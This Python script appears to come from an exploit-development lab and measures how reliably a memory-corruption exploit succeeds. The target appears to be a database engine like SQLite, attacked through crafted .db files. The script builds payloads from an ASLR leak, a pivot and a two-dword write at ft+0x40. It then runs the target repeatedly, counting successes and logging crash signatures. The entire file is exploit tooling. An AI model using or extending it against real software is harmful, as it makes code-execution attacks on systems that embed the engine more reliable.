#!/usr/bin/env python3
"""exp_rate.py - stability of the dynamic mount write (N=2 dwords at ft+0x40):
  C_dyn  : dword 0 value computed in SQL from the leak (varies each run, ASLR)
  C_stat : dword 0 static (0x55667788); only the pivot P3 is dynamic

Measures the success rate over N runs and prints a failing run's signature
(rc line, presence of the write, segv).  Hypothesis tested: the intermittent
failures come from the framing 0x01 constraint hitting the *dynamic* marker
bytes (random per run).
"""
import os, re, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_w80, lab

N = int(sys.argv[1]) if len(sys.argv) > 1 else 60


def build(tag, dyn):
    vals = [0x55667788 if not dyn else 0, 0xDEAD0001]
    dyn_values = {0: gen_w80.expr_leak_add(0x1234ABCD)} if dyn else {}
    pay, patches = exp_build(tag, vals, dyn_values)
    import gen_pw
    src = os.path.join(lab.WORK, 'src_%s.db' % tag); db = os.path.join(lab.WORK, '%s.db' % tag)
    gen_pw.build(src, pay, 42, 1016, None)
    gen_w80.build_dyn(src, db, patches, nrow=2)
    return db


def exp_build(tag, values, dyn_values):
    import exp_dynmax as E
    pay, patches = E.make_payload(tag, 'goto0', values, dyn_values=dyn_values)
    patches[0] = (patches[0][0], gen_w80.expr_leak_add(0x40 - 36))
    return pay, patches


def measure(tag, db):
    ok = 0; fails = []
    import exp_dynmax as E
    for i in range(N):
        p = lab.run(db, os.path.join(lab.WORK, 'o%s.db' % tag), {'NB_FTSTAB': '1'})
        rows = E.parse_ft(p.stderr)
        ft = rows.get(0)
        good = False
        if ft and ft[1] != 0 and ft[2] == 0xDEAD0001:
            good = True
        if good:
            ok += 1
        else:
            rc = p.stdout.strip()[:90]
            fails.append((i, rc, 'NBSEGV' in p.stderr, ft[1] if ft else None))
    print('%s: %d/%d OK (%d fail)' % (tag, ok, N, N - ok))
    for f in fails[:6]:
        print('  fail run %d: rc-line=%r segv=%s iSavepoint=%s' % f)
    return ok


if __name__ == '__main__':
    ok1 = measure('C_dyn', build('C_dyn', True))
    ok2 = measure('C_stat', build('C_stat', False))
